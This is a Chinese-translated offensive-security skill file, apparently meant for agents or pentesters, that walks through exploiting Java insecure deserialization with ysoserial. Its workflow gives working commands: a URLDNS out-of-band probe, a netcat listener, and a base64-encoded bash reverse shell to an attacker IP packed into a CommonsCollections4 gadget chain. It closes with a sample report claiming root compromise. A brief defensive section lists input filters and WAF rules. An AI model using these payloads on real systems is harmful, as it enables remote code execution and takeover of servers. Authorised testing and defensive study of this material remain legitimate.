---
name: java-insecure-deserialization-ysoserial
title: Java 不安全反序列化（`ysoserial`）
description: 利用 Java 不安全反序列化漏洞实现远程代码执行（RCE）。识别在 HTTP 参数、Cookie 或 Socket 中直接传递的序列化 Java 对象（例如 `rO0AB...`）。使用 `ysoserial` 精心构造恶意 Payload 链，利用应用程序 classpath 中固有的易受攻击的 Gadget 库（如 CommonsCollections）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [java, deserialization, ysoserial, rce, application-security, bug-bounty, weblogic, jboss]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deserialization/java-insecure-deserialization-ysoserial/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Java 不安全反序列化（`ysoserial`）

## 使用场景
- 当发现一个基于 Java 的 Web 应用程序（例如 WebLogic、JBoss、Tomcat）直接接受以 `rO0AB...` 开头的任意 Base64 编码字符串，或包含十六进制魔术字节 `AC ED 00 05` 的原始二进制流时。
- 在高级黑盒渗透测试过程中，当简单的 Web 漏洞（XSS/SQLi）不存在，而你需要确定性的远程代码执行（RCE），从而直接深入穿透服务器端深层逻辑时。
- 利用 DNS 交互执行带外（OOB）盲测，以验证后端架构确实在解析并执行 Java 对象时。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别 Java 序列化对象（特征签名）

```text
# 概念：序列化将一个复杂的 Java 对象（例如一个包含用户名、ID 和权限的 'User' 类）
# 精确地转换为一个扁平的字节流。
# 反序列化则将该字节流重新转换为服务器内存中活生生的对象。
# 如果服务器在未经验证的情况下反序列化用户提供的任何对象，就会发生 RCE。

# 1. Base64 编码格式（常见于 Cookie 或隐藏表单字段）
# 编码字符串：`rO0ABXNyAA5qYXZhLmxhbmcu...`
# - `rO0AB` 是 Base64 编码特有的标志，专门转换原始 Java 魔术字节。

# 2. 原始二进制 / 十六进制格式（常见于原始 TCP Socket 或自定义 API 调用）
# 魔术字节：`AC ED 00 05`
# - 标识使用 JVM 协议写入的 ObjectOutputStream。
```

### 阶段 2：理解 Gadget 链

```text
# 概念：我们无法直接指示服务器使用自定义类执行 `Runtime.exec("calc.exe")`，
# 因为服务器的 classpath 中并没有我们的自定义类。
# 我们必须构造一条“Gadget 链”——一连串深度嵌套的、
# 在远程服务器上已经存在的既有类（例如
# 易受攻击版本的 Apache CommonsCollections、Spring、Hibernate、Groovy）。

# `ysoserial` 自动化了精确排列这些 Gadget 链的繁琐工作，
# 从而构造出我们指定的命令。
```

### 阶段 3：带外（OOB）测试（盲识别）

```bash
# 概念：通过反序列化实现的标准 RCE 几乎总是盲的。我们不会收到
# 确认执行的响应。我们必须迫使服务器实际执行
# 一次 DNS Ping，以确凿地证明执行发生了。

# 1. 使用 Burp Collaborator 或 interact.sh 生成一个 OOB URL
# URL: `vulnerable123.burpcollaborator.net`

# 2. 使用 ysoserial 生成 `URLDNS` Payload。
# `URLDNS` 链存在于核心 Java 标准库（JRE）之中，
# 保证无需依赖第三方易受攻击组件即可执行。
java -jar ysoserial.jar URLDNS "http://vulnerable123.burpcollaborator.net" > payload_urldns.bin

# 3. 对生成的二进制数据块进行 Base64 编码，以便通过 HTTP 传输。
cat payload_urldns.bin | base64 -w0

# 4. 将 `rO0AB...` Base64 字符串直接注入存在漏洞的 HTTP Cookie 参数。
# 如果你的 Collaborator 服务器收到源自目标应用服务器的 DNS 解析查询，
# 则 Java 反序列化漏洞就得到了绝对确认。
```

### 阶段 4：远程代码执行（RCE Payload）

```bash
# 概念：我们已经证明漏洞确实存在。现在逐一尝试大量
# 第三方 Gadget 链（CommonsCollections1 到 7 等），试图实现
# 操作系统级别的命令执行。

# 1. 在攻击机上启动 Netcat 监听（端口 4444）。
nc -lvnp 4444

# 2. 构造反向 Shell 命令，以绕过 Java 严格的 `Runtime.exec`
# 字符串分词解析限制。
# Payload: `bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuNS80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}`

# 3. 使用 `CommonsCollections4` Gadget 链生成恶意序列化对象。
java -jar ysoserial.jar CommonsCollections4 'bash -c {echo,YmFzaCAtaSA...}|{base64,-d}|{bash,-i}' > exploit.bin
cat exploit.bin | base64 -w0

# 4. 将最终 Payload 注入存在漏洞的参数（例如 `ViewState` 变量或认证 Cookie）。
# 5. 在 Netcat 监听上接收 root 反向 Shell！
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Discover `rO0AB...` Base64 string in HTTP Cookie] --> B[Generate `URLDNS` payload utilizing `ysoserial`]
    B --> C[Send payload containing Burp Collaborator URI]
    C --> D{Collaborator receives DNS Query natively?}
    D -->|No| E[Server possesses strict strict Input validation natively/ObjectInputFilters (LookAhead)]
    D -->|Yes| F[Java Deserialization definitively confirmed! Execute blind RCE attempts.]
    F --> G[Generate diverse payload uniquely utilizing `CommonsCollections1-7`, `Spring1`, `Hibernate1`]
    G --> H[Encode dynamically evaluating Base64 and URL encoding sequentially]
    H --> I[Send payloads probing for Reverse Shell execution]
    I -->|No Shell| J[Attempt alternative payload types exclusively creating specific files (`touch /tmp/pwned`) demonstrating blind execution unequivocally]
```


## 🔵 蓝队检测与防御
- **实施 Java ObjectInputFilters**：现代 Java（JDK 9+）提供了内建的反序列化白名单机制（`java.io.ObjectInputFilter`）。应明确定义一份严格的强制前瞻（Look-Ahead）列表，拒绝任何并非由本组织专门开发的类在任何实例化之前被创建。系统性地拒绝 `org.apache.commons.collections.*` 这类类，可从根本上杜绝 Gadget 链执行。
- **严格的 WAF 签名**：禁止在 Web 参数中传输任意序列化对象。配置 Cloudflare WAF 等模式，阻断任何以 `rO0AB` Base64 字符串开头的 HTTP POST、GET 或 Cookie 参数，或原始 API 输入中包含 `AC ED 00 05` 序列的请求。
- **架构重构（JSON/Protocol Buffers）**：从根本上禁止开发者使用原生 Java 序列化架构（`java.io.Serializable`），强制要求仅集成结构化、强类型的数据格式，例如 JSON（使用安全的、类型安全的 Jackson 配置，避免多态实例化），以确保结构完整性。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 反序列化（Deserialization） | 从客户端提供的抽象扁平字节序列中重建复杂的语言特定数据结构的易变过程 |
| Gadget 链（Gadget Chain） | 一种精巧的技术序列，将位于易受攻击的第三方库（例如 Apache Commons）深处、看似无害的代码片段组合起来，在实例化生命周期中触发毁灭性的 RCE |
| ysoserial | 首屈一指的基础性漏洞利用工具包，专门用于生成大量定制的 Java Gadget 链，以实现任意命令执行 |
| 魔术字节（`AC ED 00 05`） | 绝对唯一的永久十六进制签名，用于识别 Java 序列化对象流的起始位置 |

## 输出格式
```
高级漏洞利用报告：通过 Java 反序列化实现远程代码执行
=============================================================================
漏洞：不安全反序列化（OWASP A08:2021）
利用工具：`ysoserial` / `URLDNS` / `CommonsCollections5`
严重程度：严重（CVSS 9.8）

描述：
主要客户支持门户（`https://support.corp.com`）使用完全未经验证的 Java 反序列化来管理用户会话持久化。

登录成功后，应用程序会统一设置一个名为 `UserSessionState` 的大型 HTTP Cookie。深入分析确认了以 `rO0AB...` 结构开头的精确 Base64 编码 Payload，表明其中包含原生 Java 序列化数据。

攻击方法：
1. 执行带外（OOB）验证，生成一个基础的 `URLDNS` 对象，向红队基础设施发起查询。服务器执行了该解析，确认其完全易受攻击。
2. 编译了一条复杂的反向 Shell 命令，利用 `ysoserial` 绕过执行限制。
3. 执行全面的 Gadget 链枚举，精确定位出后端应用集成了易受攻击的 `Apache Commons Collections 5` 版本。
4. 该 Base64 编码的 Payload 迫使 JVM 启动 `/bin/bash`，回连至红队的 Netcat 监听器。

影响：
对手获得了对底层 Linux 应用服务器的绝对、不受限制的 `root` 命令执行能力。实现了完全的系统沦陷。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[Deserialization of untrusted data](https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data)
- RootedSec (frohoff)：[ysoserial Release Notes](https://github.com/frohoff/ysoserial)
- PortSwigger：[Insecure Deserialization exploitation techniques](https://portswigger.net/web-security/deserialization)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deserialization/java-insecure-deserialization-ysoserial/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
